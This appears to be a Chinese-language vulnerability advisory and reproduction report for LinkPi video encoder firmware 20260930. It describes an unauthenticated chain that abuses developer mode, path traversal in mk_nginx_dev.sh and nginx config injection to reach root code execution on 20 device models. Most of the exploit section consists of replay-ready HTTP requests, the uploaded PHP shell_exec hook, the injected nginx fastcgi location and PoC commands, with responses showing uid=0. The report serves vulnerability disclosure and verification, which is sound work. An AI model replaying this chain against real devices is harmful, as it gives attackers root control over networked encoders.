# VULN-relay-devmode-nginxconf-rce —— LinkPi 20260930 多机型（20/28 机型 PASS，一 ID 一根因）：未认证启用开发者模式 + `mk_nginx_dev.sh` 路径穿越改写 nginx 配置 → root RCE

> **一 ID 一根因**：同一 ID 跨机型为同一根因，CVE 申请计一个 CVE，受影响机型在 affected 中逐机型列出。本文件是它的聚合文档。

- **受影响机型（20/28，均 PASS）**：c3531dv200, dec2, dp01, enc1pro, enc1v3, enc2v2_hi3531dv200, enc2v2_ss528, enc2v3, enc4_hi3531dv200, enc4_ss528, enc4s, enc4sp, enc5v2, enc8, encs1, encs1pro, encshv2, rec1, uvc2, vga1
- **代表机型**：`enc2v3`（SS528V100）——本目录 `poc/VULN-relay-devmode-nginxconf-rce.py`、`evidence/VULN-relay-devmode-nginxconf-rce.pcap` 取自该机型
- **证据**：`evidence/VULN-relay-devmode-nginxconf-rce.pcap`（172 帧，sha256 `1b71d886d4f7c2409c21f33bb0f306da55d80d7992ed21c6f4cb2b6e688429d3`，nonce `RV-504b8371ee60bc018a370ebb`）；`poc/VULN-relay-devmode-nginxconf-rce.py`
- **估计严重度**：9.8（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H）
- **未列入机型（8/28）**：ahd01, enc1, enc1v2, enc2, enc5, enc9, encsh, mini（未取得 PASS 校验，不计入本 ID 的受影响机型声明）

## 受影响机型与逐机型证据（20/28）

| # | 机型 | 芯片 | 结论 | 校验时间 (UTC) | PCAP 帧数 | manifest 证据摘要 |
|---|---|---|---|---|---|---|
| 1 | c3531dv200 | HI3531DV200 | PASS | 2026-12-20T03:38:51Z | 172 | GET /hook_7d14308d.php -> 'DEVMODE_RV-803842c5253bbb89a8e78864\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(root),1001(audio)' |
| 2 | dec2 | SS626V100 | PASS | 2026-12-20T03:32:59Z | 172 | GET /hook_2d971cfb.php -> 'DEVMODE_RV-26fa0712ad3bbee6c63e200f\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(root)' |
| 3 | dp01 | SS524V100 | PASS | 2026-12-20T03:39:40Z | 172 | GET /hook_dfe476d7.php -> 'DEVMODE_RV-b7adf55b2408eb4cf4831cc7\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(root)' |
| 4 | enc1pro | SS928V100 | PASS | 2026-12-20T03:17:05Z | 172 | GET /hook_501aba17.php -> 'DEVMODE_RV-1dacaa04517152486f54efd8\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(root),1001(audio)' |
| 5 | enc1v3 | SS524V100 | PASS | 2026-12-20T03:41:30Z | 172 | GET /hook_d22bf636.php -> 'DEVMODE_RV-a44648a94559c9683d90e9bd\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(root)' |
| 6 | enc2v2_hi3531dv200 | HI3531DV200 | PASS | 2026-12-20T03:44:37Z | 172 | GET /hook_edd9cc5a.php -> 'DEVMODE_RV-267d69db995ab5be505977fb\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(root),1001(audio)' |
| 7 | enc2v2_ss528 | SS528V100 | PASS | 2026-12-20T02:56:46Z | 172 | GET /hook_9508ead2.php -> 'DEVMODE_RV-1e45c0d4b3c856a1845a1a07\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(root),1001(audio)' |
| 8 | enc2v3 | SS528V100 | PASS | 2026-12-20T03:28:31Z | 172 | GET /hook_675d123c.php -> 'DEVMODE_RV-504b8371ee60bc018a370ebb\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(root),1001(audio)' |
| 9 | enc4_hi3531dv200 | HI3531DV200 | PASS | 2026-12-20T03:44:55Z | 172 | GET /hook_610fb40f.php -> 'DEVMODE_RV-5a64131d6620c67911797973\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(root),1001(audio)' |
| 10 | enc4_ss528 | SS528V100 | PASS | 2026-12-20T03:08:54Z | 172 | GET /hook_f501d025.php -> 'DEVMODE_RV-934ae3fd21065b991a7b23fe\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(root),1001(audio)' |
| 11 | enc4s | SS524V100 | PASS | 2026-12-20T03:48:12Z | 172 | GET /hook_089b7199.php -> 'DEVMODE_RV-727849a87b92c3c2dab91b4a\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(root)' |
| 12 | enc4sp | SS528V100 | PASS | 2026-12-20T03:04:15Z | 172 | GET /hook_3de0410d.php -> 'DEVMODE_RV-0a51901795ba440e5d215b19\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(root),1001(audio)' |
| 13 | enc5v2 | SS528V100 | PASS | 2026-12-20T04:00:52Z | 172 | GET /hook_f0e14ac1.php -> 'DEVMODE_RV-dacec426dfffccd638a3ab0f\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(root),1001(audio)' |
| 14 | enc8 | SS528V100 | PASS | 2026-12-20T02:55:57Z | 172 | GET /hook_0eed8678.php -> 'DEVMODE_RV-6d7ea237009fd89a672c70fa\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(root),1001(audio)' |
| 15 | encs1 | SS524V100 | PASS | 2026-12-20T03:48:30Z | 172 | GET /hook_c22b050f.php -> 'DEVMODE_RV-446621e25244fc20d3faad1f\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(root)' |
| 16 | encs1pro | SS928V100 | PASS | 2026-12-20T03:21:56Z | 172 | GET /hook_68957f45.php -> 'DEVMODE_RV-8481cd1964d17a0920e14217\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(root),1001(audio)' |
| 17 | encshv2 | SS524V100 | PASS | 2026-12-20T03:54:23Z | 172 | GET /hook_29241962.php -> 'DEVMODE_RV-6b2c66b5e22b628e8071e9e3\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(root)' |
| 18 | rec1 | SS524V100 | PASS | 2026-12-20T03:50:48Z | 172 | GET /hook_1166d248.php -> 'DEVMODE_RV-4ac63bdab9e19002891fe931\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(root)' |
| 19 | uvc2 | SS524V100 | PASS | 2026-12-20T02:43:56Z | 172 | GET /hook_7e2a3e5e.php -> 'DEVMODE_RV-af8744a8e126f844870e1a78\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(root)' |
| 20 | vga1 | SS524V100 | PASS | 2026-12-20T04:00:41Z | 172 | GET /hook_024527d2.php -> 'DEVMODE_RV-2a8e612da3c1c43516fba2f1\|REMOTE=192.168.65.1\|uid=0(root) gid=0(root) groups=0(root)' |

> 逐机型的完整证据（pcap/poc/report/MANIFEST.json）保留在 28 个机型交付目录 `linkpi_<model>_20260930/`。

---

以下为代表机型 `enc2v3` 的完整复现报告（原文）：

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC2V3（SigmaStar SS528V100，ARM aarch64），固件 build **20260930**
  （镜像 digest：`sha256:64f3f575225ef0572a9ed45f2d5d011630ea49024c21da72d22fc4e61e08910f`）
- 组件：`/link/webflex/link/relay.php` → `Link\Ctx\Conf::updateDeveloperConf()`（`link/ctx/conf.php:341-360`）→ `/link/script/shell/mk_nginx_dev.sh` → `/usr/nginx/conf/web.conf`
- 根因：
  - `/link/webflex/link/relay.php` 未鉴权即派发 `Link\Ctx\<class>::<func>`；`Conf::updateDeveloperConf($param)`（conf.php:343-360）把请求 JSON 原样写入 `/link/script/config/developer.json`，并在 `enable` 为真时 `exec('/link/script/shell/mk_nginx_dev.sh')`。
  - `mk_nginx_dev.sh` 把 `developer.json.current` 直接拼进路径（`/link/script/project/${active_project}/project.json`、`${web_dir}`、`${nginx_include_path}`），不做 `..` 或路径校验：`current="../../../root/usb/<dir>"` 可逃出 `/link/script/project` 指到攻击者自己的 `/root/usb/<dir>`。
  - `project.json` 的 `nginx.root`/`nginx.includeFile` 被拼成 `include <path>;` 写进生成的 server{} 块（`/usr/nginx/conf/script.conf` → 覆盖 `web.conf` → `nginx -s reload`），攻击者上传的 include 文件因此进入 nginx 配置（可设任意 `fastcgi_param SCRIPT_FILENAME`）。
  - php-fpm 以 root 运行（`-R`）；`GET /<hook>.php` 由注入的 fastcgi location 把 `/root/usb/<dir>/w/<hook>.php` 交给 php-fpm 执行 → root RCE。
- 触发：未认证四段链：`/link/relay.php root/createStorageFolder` 建目录 → `/link/upd/uploadStorage.php` 上传 `project.json` / `hook.php` / `x.conf` → 两次 `/link/relay.php conf/updateDeveloperConf`（先 `enable=false` 落盘 `developer.json`，再 `enable=true` 触发 `mk_nginx_dev.sh`）→ `GET /<hook>.php`。
- 可观察现象（实测）：
  - 对照：`GET /dashboard.php` 302 登录；`GET /<hook>.php` 触发前 404。
  - 未认证 `relay root/createStorageFolder` 与 `/link/upd/uploadStorage.php` 在 `/root/usb/<dir>/{w,n}` 落地 `project.json`、`hook.php`、`x.conf`（均 200 `success`）。
  - `conf/updateDeveloperConf` 两次调用均返回 200 `保存成功`；只写 `developer.json`（`enable=false`）时 `GET /<hook>.php` 仍 404（对照），`enable=true` 后 nginx reload。
  - 触发后 `GET /<hook>.php` 返回 `DEVMODE_<nonce>|REMOTE=192.168.65.1|uid=0(root) gid=0(root) groups=0(root),1001(audio)`；vendor `/login.php` 不再是 200（`web.conf` 已被 `script.conf` 覆盖）。
  - 写入的 `/usr/nginx/conf/script.conf` 中 `root /link/script/project/../../../root/usb/<dir>/w;` 与 `include /link/script/project/../../../root/usb/<dir>/n/x.conf;` 可见（容器内文件，非 HTTP 判据）。
- 证据：`evidence/VULN-relay-devmode-nginxconf-rce.pcap`（172 帧，sha256 `1b71d886d4f7c2409c21f33bb0f306da55d80d7992ed21c6f4cb2b6e688429d3`）、`poc/VULN-relay-devmode-nginxconf-rce.py`、本报告
- 估计严重度：9.8（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H）

## 2. 前置条件与边界

- 需要的配置：出厂默认（`/link/webflex/link/relay.php` 无会话检查；php-fpm 以 root 运行；`/root/usb` 与 `/link/script/shell/mk_nginx_dev.sh`、`/link/script/project` 出厂即存在）。触发条件：能访问 Web 端口 80；全链路无需任何凭据/会话。
- 容器复现的前置（见 §3「本轮改动」）：`mk_nginx_dev.sh` 用 `procExists nginx`（`ps -eo comm | grep -w nginx`）决定 reload 还是另起 nginx；本容器入口用 `/qemu-aarch64-static` 启动 vendor nginx，进程 comm 是 `qemu-aarch64-st`（不是 `nginx`），`procExists nginx` 为假 → 脚本会尝试另起一个 master 并因 :80 已被占用而失败，注入的 `web.conf` 不生效。真机上 nginx 原生运行（comm=nginx），走 `-s reload` 分支。本轮用 `docker exec` 在容器内把 qemu 复制为 `/hostbin/nginx` 并用它重启同一个 vendor nginx 二进制（comm 变成 `nginx`，二进制/镜像均未改），之后走真机路径。
- 与已交付条目的关系：`CVE-2026-155911` 与 `VULN-relay-ctx-cmdinj-multi` 是同一未认证 relay 派发器下各方法的 `exec` 命令注入；本条不是命令注入（参数不经 shell），而是 `updateDeveloperConf` 把请求数据写进 `developer.json`、`mk_nginx_dev.sh` 以 `current` 作路径组件（路径穿越）读取攻击者上传的 `project.json`，把攻击者 include 文件写进 nginx server 配置 → 注入 fastcgi location → 执行上传的 PHP。与 `VULN-relay-updaterecordfilesname-traversal-rce`（目录 rename 到 webroot）也不同。
- 辅助步骤 `createStorageFolder` / `uploadStorage.php` 本身只写 `/root/usb`（拒绝 `..`），不单独构成越界；它们是本链的落盘原语。
- 附加影响：`web.conf` 被 `script.conf` 覆盖后 vendor Web UI（/link/webflex）不再提供，直至还原（再调 `updateDeveloperConf` `enable=false` 或重启）。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-enc2v3-20260930.zip`（192,650,390 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/SS528/rootfs/rootfs-enc2v3-20260930.zip`；
  需经代理下载）
  - zip sha256：`7c27829c034662eba33ec65468fa1ba91c1a614a86ef9587eceed76ee4c83470`
  - 包内 `rootfs.ext4` 是 **Android sparse ext4 v1.0**（magic 0xed26ff3a，block=4096，total_blks=256000，
    4261 chunks，392,792,024 字节）sha256：`255d75174edeb9fa1063341b0b8dc28ee3fe019b2a235d88ae735ede8ad1162d`
  - 解包：`python3 tools/sparse_to_raw.py unz/rootfs.ext4 rootfs.raw`（raw 1000 MiB，sha256 `edb89e60a74eb09d039e2835994945c4068ad0ede730e794915a2a3db89dec83`）
    → `debugfs -R "rdump / extracted/rootfs" rootfs.raw`（e2fsprogs 1.47.4，
    `/opt/homebrew/opt/e2fsprogs/sbin/debugfs`）；包内另有 `kernel`、`u-boot.bin`、`record.ext4`、`update.bin` 等，
    未放进镜像。
  - 文件核对（对比同芯片 ENC2V2 SS528V100 20260930 的解包 rootfs）：全 rootfs 仅 13 个文件不同
    （`link/config/{fac,board.json,config.json,hardware.json,group.json,netManager.json}`、`link/config/default/`
    下对应 5 个、`link/script/developer/.git/{index,logs/HEAD}`；另有 enc2v2 残留 `.board.json.swp` 本机型没有）。
    `/link/webflex`（499 个文件）、`/usr/nginx/conf`、`/link/shell` 与 ENC2V2（SS528V100）逐字节一致
    （`diff -rq` 无差异）；`link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`，
    `link/webflex/link/upgrade.php` md5 `c780e735676a9e0c1e34fc9413516c4f`。→ 既有 VULN 的 Web/脚本层根因原样存在。
- **镜像**：`linkpi-enc2v3:20260930`（完整镜像名带配置的 image_prefix）
  - digest：`sha256:64f3f575225ef0572a9ed45f2d5d011630ea49024c21da72d22fc4e61e08910f`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样；**ARM aarch64**（glibc 2.29，`/lib/ld-linux-aarch64.so.1`）。
    宿主机同为 aarch64，但厂商静态二进制是自解包/自重定位启动，在 Apple-silicon 的 Docker VM CPU 上直接执行会
    SIGILL；因此厂商 php-fpm / nginx 都经 `qemu-aarch64-static`（7.2.22，Debian arm64 `qemu-user-static` 包）运行。
  - 启动：`docker run -itdP <image>`（仅发布 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）。
  - 厂商配置原样：`/usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`（PHP 8.0.28，php-fpm 以 root `-R` 运行）；
    `/usr/nginx/sbin/nginx -p /usr/nginx`（nginx **1.22.1** + nginx-http-flv-module **1.2.4**）。
  - `/usr/nginx/sbin/nginx` 是 lab wrapper（`exec /qemu-aarch64-static /usr/nginx/sbin/nginx.bin "$@"`），
    厂商原二进制未改保留为 `nginx.bin`（sha256 `2f747d4e3e2a6ed905db3c5418ca351c2d778e26d8dd312cd5e46650d9a0c038`）。
    原因：php-fpm 在 qemu-user 下的 `exec()` 是宿主 execve，直接跑静态自解包 nginx 会 SIGILL，
    `relay.php root/setLphAuth` 的 `nginx -s reload` 必须经 wrapper 回到 qemu。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测 `VERIFY_IMAGE: PASS`
    （/login.php -> HTTP 200，9132B，title LinkPi）。
- **本机型特征**（对比同芯片 ENC2V2 SS528V100 20260930）：
  1. 芯片 **SigmaStar SS528V100**，**ARM aarch64**（glibc 2.29）；
  2. `/link/webflex`（499 个文件）、`/usr/nginx/conf`、`/link/shell` 与 ENC2V2（SS528V100）逐字节一致 → Web 层根因原样存在；
  3. **BusyBox v1.31.1**（2023-01-30 15:39:25 CST，md5 `3497401985270feb47a4fe20fe9d207b`）——
     `tar` 拒绝 symlink 成员；
  4. PHP 8.0.28 → `VULN-lph-login-typejuggling-auth-bypass` 仍可达；
  5. **有 `/link/bin/Monitor`**：`app.sh` 的 `mk_mon_monitor` 只对 HI3521DV100 / 3531DV100 / 3531DV200 / 3516CV610
     跳过 Monitor，`chip=SS528V100` 会启动 `sleep 3 && /link/bin/Monitor` → `/RPC6`(7020) 有后端。
     `VULN-jsonrpc-null-deref-dos` 按 ENC4S/ENC1 口径打 `/RPC6` Monitor（基线 `remote.getState`）实测 PASS；
  6. `/link/bin` 集合：Encoder、Logger、Monitor、NetManager、OLED、PortCtrl、PTZ、Scriptor、TFT、gdb、mqtt、rtc、sls、
     frpc、avahi-daemon、dbus-daemon、`onvif/`（`onvif_srvd`、`wsdd`）；
  7. `/etc/group`：`root::0:`，`audio:x:1001:root` → BusyBox `id` 输出
     `uid=0(root) gid=0(root) groups=0(root),1001(audio)`（gid 仍是 0，组名 root）；
  8. `service.json` 一致：telnet/ssh/php/nginx/crond/onvif/ndi/sls=true，frp/trans=false；
     `hardware.json`：fac=`ENC2V3`，model=`ENC2V3`，chip=`SS528V100`，`gpio.type`=sysfs、
     `gpio.mux`=`bspmm 0x010FF0048 0x1000`、`gpio.index`=`201`；`interfaceV` 为 HDMI-A / HDMI-B；
     `extraVo`=`HDMI2`、`eth1`=false、`remote`=true、`button`=false（ENC2V2 为 `extraVo`=VGA、`eth1`=true、`remote`=false）。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh` / `app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无镜像改动；用 docker exec 在容器内把 qemu 复制为 /hostbin/nginx 并用它重启同一个 vendor nginx 二进制（comm 变成 nginx，等价于真机 nginx 原生运行），之后走 mk_nginx_dev.sh 的 `procExists nginx` 真机分支；vendor 二进制与镜像均未改。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc2v3_20260930 linkpi-enc2v3:20260930
PORT=$(docker port linkpi_enc2v3_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
docker exec linkpi_enc2v3_20260930 /hostbin/busybox sh -c 'cp /qemu-aarch64-static /hostbin/nginx; chmod 755 /hostbin/nginx; kill $(cat /usr/nginx/logs/nginx.pid); sleep 1'
docker exec -d linkpi_enc2v3_20260930 /hostbin/busybox sh -c '/hostbin/nginx /usr/nginx/sbin/nginx.bin -p /usr/nginx'
# 等 /login.php 返回 200 后再运行 PoC（此时 ps -eo comm 可见 comm=nginx）
bash $KIT/scripts/repro-verify.sh poc/VULN-relay-devmode-nginxconf-rce.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-relay-devmode-nginxconf-rce \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 17 | `GET /hook_675d123c.php` | 404 |  |
| 30 | `POST /link/relay.php` | 200 |  |
| 44 | `POST /link/relay.php` | 200 |  |
| 58 | `POST /link/relay.php` | 200 |  |
| 72 | `POST /link/upd/uploadStorage.php` | 200 |  |
| 86 | `POST /link/upd/uploadStorage.php` | 200 |  |
| 100 | `POST /link/upd/uploadStorage.php` | 200 |  |
| 115 | `POST /link/relay.php` | 200 |  |
| 127 | `GET /hook_675d123c.php` | 404 |  |
| 140 | `POST /link/relay.php` | 200 |  |
| 153 | `GET /hook_675d123c.php` | 200 |  |
| 165 | `GET /login.php` | 404 |  |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-504b8371ee60bc018a370ebb
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=b61adf110561d763de12ba5bb925a297; path=/
Location: /login.php
```

### 第 2 步：对照：触发前 `GET /hook_<hex>.php` → 404

```http
GET /hook_675d123c.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-504b8371ee60bc018a370ebb
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html; charset=UTF-8

File not found.
```

### 第 3 步：准备：未认证 `POST /link/relay.php` → `root/createStorageFolder` 建 `/root/usb/dm_<hex>`

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 79
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-504b8371ee60bc018a370ebb
Connection: close

{"url": "root/createStorageFolder", "data": {"dir": "", "name": "dm_ae2b3717"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=c2f890e35973e5b6b10fbe3006553ecc; path=/

{
    "data": "",
    "status": "success",
    "msg": "创建成功"
}
```

### 第 4 步：准备：同上建子目录 `w`（再建 `n`，略）

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 80
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-504b8371ee60bc018a370ebb
Connection: close

{"url": "root/createStorageFolder", "data": {"dir": "dm_ae2b3717", "name": "w"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=3add4d1e33e82596a55bccc1d1281399; path=/

{
    "data": "",
    "status": "success",
    "msg": "创建成功"
}
```

### 第 5 步：准备：未认证 `POST /link/upd/uploadStorage.php` 上传 `project.json`（multipart 原文，`web.root=w`、`nginx.root=n`、`nginx.includeFile=x.conf`）

```http
POST /link/upd/uploadStorage.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 420
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: multipart/form-data; boundary=----vulprobe0721197d757eaa18
X-Repro-Nonce: RV-504b8371ee60bc018a370ebb
Connection: close

------vulprobe0721197d757eaa18
Content-Disposition: form-data; name="path"

dm_ae2b3717
------vulprobe0721197d757eaa18
Content-Disposition: form-data; name="file"; filename="project.json"
Content-Type: application/octet-stream

{"projectName": "dmprobe", "config": {"root": "c"}, "web": {"root": "w", "entryPage": "index.php"}, "nginx": {"root": "n", "includeFile": "x.conf"}}
------vulprobe0721197d757eaa18--
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=5b669e74218601790257095a3ba94b21; path=/

{
    "data": "",
    "status": "success",
    "msg": "上传成功"
}
```

### 第 6 步：准备：上传 `hook_<hex>.php`（回显 nonce 与 `id`）

```http
POST /link/upd/uploadStorage.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 384
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: multipart/form-data; boundary=----vulprobe985408030f859986
X-Repro-Nonce: RV-504b8371ee60bc018a370ebb
Connection: close

------vulprobe985408030f859986
Content-Disposition: form-data; name="path"

dm_ae2b3717/w
------vulprobe985408030f859986
Content-Disposition: form-data; name="file"; filename="hook_675d123c.php"
Content-Type: application/octet-stream

<?php echo "DEVMODE_RV-504b8371ee60bc018a370ebb|REMOTE=".$_SERVER["REMOTE_ADDR"]."|".shell_exec("id"); ?>
------vulprobe985408030f859986--
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=5a06974a603aab9b723113fa2e1c32ba; path=/

{
    "data": "",
    "status": "success",
    "msg": "上传成功"
}
```

### 第 7 步：准备：上传 `x.conf`（nginx include：`location = /hook_<hex>.php` + `fastcgi_param SCRIPT_FILENAME /root/usb/dm_<hex>/w/hook_<hex>.php`）

```http
POST /link/upd/uploadStorage.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 789
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: multipart/form-data; boundary=----vulprobe4cc3128a2abbda0b
X-Repro-Nonce: RV-504b8371ee60bc018a370ebb
Connection: close

------vulprobe4cc3128a2abbda0b
Content-Disposition: form-data; name="path"

dm_ae2b3717/n
------vulprobe4cc3128a2abbda0b
Content-Disposition: form-data; name="file"; filename="x.conf"
Content-Type: application/octet-stream

location = /hook_675d123c.php {
    fastcgi_pass 127.0.0.1:9000;
    fastcgi_param SCRIPT_FILENAME /root/usb/dm_ae2b3717/w/hook_675d123c.php;
    fastcgi_param REQUEST_METHOD $request_method;
    fastcgi_param QUERY_STRING $query_string;
    fastcgi_param CONTENT_TYPE $content_type;
    fastcgi_param CONTENT_LENGTH $content_length;
    fastcgi_param REQUEST_URI $request_uri;
    fastcgi_param SERVER_PROTOCOL $server_protocol;
    fastcgi_param GATEWAY_INTERFACE CGI/1.1;
    fastcgi_param REMOTE_ADDR $remote_addr;
}

------vulprobe4cc3128a2abbda0b--
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=b4badc58671b4edf37cd4871e8df2507; path=/

{
    "data": "",
    "status": "success",
    "msg": "上传成功"
}
```

### 第 8 步：触发 1：未认证 `POST /link/relay.php` → `conf/updateDeveloperConf` `enable=false`：把 `current=../../../root/usb/dm_<hex>` 写进 `/link/script/config/developer.json`

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 106
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-504b8371ee60bc018a370ebb
Connection: close

{"url": "conf/updateDeveloperConf", "data": {"current": "../../../root/usb/dm_ae2b3717", "enable": false}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=bbc1f49d4a8f5e7edc3f466ac3b2809d; path=/

{
    "data": "",
    "status": "success",
    "msg": "保存成功"
}
```

### 第 9 步：对照：只写 `developer.json` 后 `GET /hook_<hex>.php` 仍 404

```http
GET /hook_675d123c.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-504b8371ee60bc018a370ebb
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html; charset=UTF-8

File not found.
```

### 第 10 步：触发 2：未认证 `POST /link/relay.php` → `conf/updateDeveloperConf` `enable=true`：`mk_nginx_dev.sh` 以 `current` 为路径组件读 `/root/usb/dm_<hex>/project.json`，把 `include .../n/x.conf` 写进 `web.conf` 并 reload nginx

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 105
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-504b8371ee60bc018a370ebb
Connection: close

{"url": "conf/updateDeveloperConf", "data": {"current": "../../../root/usb/dm_ae2b3717", "enable": true}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=4259fc00fe98f993ae1e8e8b50c7b582; path=/

{
    "data": "",
    "status": "success",
    "msg": "保存成功"
}
```

### 第 11 步：读回：`GET /hook_<hex>.php` → 200，`DEVMODE_<nonce>|REMOTE=…|uid=0(root)…`（注入的 fastcgi location 执行上传的 PHP）

```http
GET /hook_675d123c.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-504b8371ee60bc018a370ebb
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

DEVMODE_RV-504b8371ee60bc018a370ebb|REMOTE=192.168.65.1|uid=0(root) gid=0(root) groups=0(root),1001(audio)
```

### 第 12 步：对照：触发后 `GET /login.php` 不再是 200（vendor `web.conf` 已被 `script.conf` 覆盖）

```http
GET /login.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-504b8371ee60bc018a370ebb
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html; charset=UTF-8

File not found.
```

## 5. 判定依据（证据）

- `evidence/VULN-relay-devmode-nginxconf-rce.pcap`：**172 帧**；sha256 `1b71d886d4f7c2409c21f33bb0f306da55d80d7992ed21c6f4cb2b6e688429d3`
- nonce：`RV-504b8371ee60bc018a370ebb`（MANIFEST 同名；PCAP 原始字节出现 **15** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57900`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: GET /dashboard.php -> 302 login.php (UI is session gated): HTTP 302 Location='/login.php'` |
| PASS | `control: GET /hook_675d123c.php -> 404 before trigger: HTTP 404` |
| PASS | `setup: relay root/createStorageFolder created /root/usb/dm_ae2b3717/{w,n} unauthenticated: HTTP 200 /dm_ae2b3717:success,dm_ae2b3717/w:success,dm_ae2b3717/n:success` |
